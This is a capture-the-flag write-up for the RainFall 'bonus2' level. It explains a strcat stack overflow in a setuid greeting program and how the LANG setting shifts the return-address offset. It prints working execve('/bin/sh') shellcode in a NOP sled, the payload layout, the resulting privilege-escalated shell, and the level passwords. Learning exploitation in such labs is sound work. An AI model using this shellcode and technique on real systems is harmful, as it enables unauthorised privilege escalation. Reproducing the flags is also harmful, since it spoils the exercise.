# bonus2

| | |
| --- | --- |
| login | `bonus2` / `579bd19263eb8655e4cf7b742d75edf8c38226925d78db8163506f5191825245` (bonus1's flag) |
| next pass (bonus3) | `71d449df0f960b36e0055eb58c14d0f5d0ddc0b35328d657f91cf0df15910587` |

setuid bonus3. Takes two arguments and greets you, in a language picked from `$LANG`:

```bash
bonus2@RainFall:~$ ./bonus2 world ""
Hello world
bonus2@RainFall:~$ LANG=nl ./bonus2 world ""
Goedemiddag! world
```

Two functions (see `source.c`). `main` stitches the two arguments into one buffer, then
`greetuser` prepends the greeting and prints it.

```
 8048577:  call strncpy         ; strncpy(buf,      argv[1], 0x28)  40 bytes
 804859a:  call strncpy         ; strncpy(buf+0x28, argv[2], 0x20)  32 bytes
 80485a6:  call getenv          ; getenv("LANG")
 ...memcmp "fi" -> language=1 ; memcmp "nl" -> language=2
 8048629:  rep movs             ; copy the 76-byte buffer down as greetuser's arg
 804862b:  call greetuser
```

`buf` holds `argv[1]` in its first 40 bytes and `argv[2]` in the next 32, back to back.
`strncpy(dst, src, n)` doesn't terminate when the source is at least `n` long, so a
40-byte `argv[1]` leaves no NUL and merges straight into `argv[2]`: one contiguous name up
to 72 bytes.

`greetuser` is where it breaks:

```
 8048487:  sub esp,0x58
 ...copies a greeting literal to [ebp-0x48] (length depends on language)
 8048517:  call strcat          ; strcat(greeting, name)
 8048522:  call puts
```

The greeting buffer is at `ebp-0x48`; the saved return address is at `ebp+4`, so there are
`0x4c` = 76 bytes from the start of the greeting to EIP. `strcat` appends the whole name
(up to 72 bytes) onto the greeting with no bound. Greeting + name easily clears 76 bytes,
so the tail of the name lands on `greetuser`'s saved EIP.

## where EIP lands

The greeting is written first, then the name right after it, so the offset to EIP depends
on the greeting's length:

| `$LANG` | greeting | length |
| --- | --- | --- |
| (unset) | `Hello ` | 6 |
| `fi` | `Hyvää päivää ` | 18 |
| `nl` | `Goedemiddag! ` | 13 |

EIP sits at name offset `76 - len`. With English (6) that's offset 70, i.e. the last two
bytes of `argv[2]` plus two bytes of the zeroed tail, so `strcat` hits the NUL before it
writes all four address bytes. `nl` (13) puts EIP at name offset 63, which is `argv[2][23]`,
well inside the 32 bytes and clear of any NUL. So: `LANG=nl`, first argument fills its 40
to force the merge, return address goes at `argv[2][23]`.

## the shell

No `system`, so I jump to my own shellcode. The stack is executable (`readelf -l` shows
`GNU_STACK ... RWE`) and ASLR is off (`randomize_va_space` is `0`): stash shellcode behind a
NOP sled in an env var and return into it.

```bash
bonus2@RainFall:~$ export LANG=nl
bonus2@RainFall:~$ export EGG=$(python -c 'print "\x90"*512 + "\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80"')
```

The tail is the same no-null 21-byte `execve("/bin/sh")` as level9 and bonus0; the setuid euid
survives `execve`, so a plain shell spawn is enough.

Find roughly where `EGG` sits with a `getenv` helper (`Ressources/getenv.c`, compiled on the
VM), keeping `LANG` set so the environment matches:

```bash
bonus2@RainFall:~$ gcc -o /tmp/getenv /tmp/b2_getenv.c
bonus2@RainFall:~$ LANG=nl /tmp/getenv EGG
0xbffffcde
```

bonus2's own copy sits a little lower (its argv is longer than the helper's), but a 512-byte
sled covers the gap, so aim into the middle at `0xbffffdde`. Payload:

- `argv[1]` = `"A"*40`: fills the first slot, no NUL, merges into `argv[2]`.
- `argv[2]` = `"B"*23` + `\xde\xfd\xff\xbf`: the return address at offset 23.

```bash
bonus2@RainFall:~$ sh /tmp/b2_exploit.sh
id
uid=2012(bonus2) gid=2012(bonus2) euid=2013(bonus3) ...
cat /home/user/bonus3/.pass
71d449df0f960b36e0055eb58c14d0f5d0ddc0b35328d657f91cf0df15910587
```

EIP lands in the sled, slides into the shellcode, euid is bonus3. `Ressources/exploit.sh`
has the whole thing.
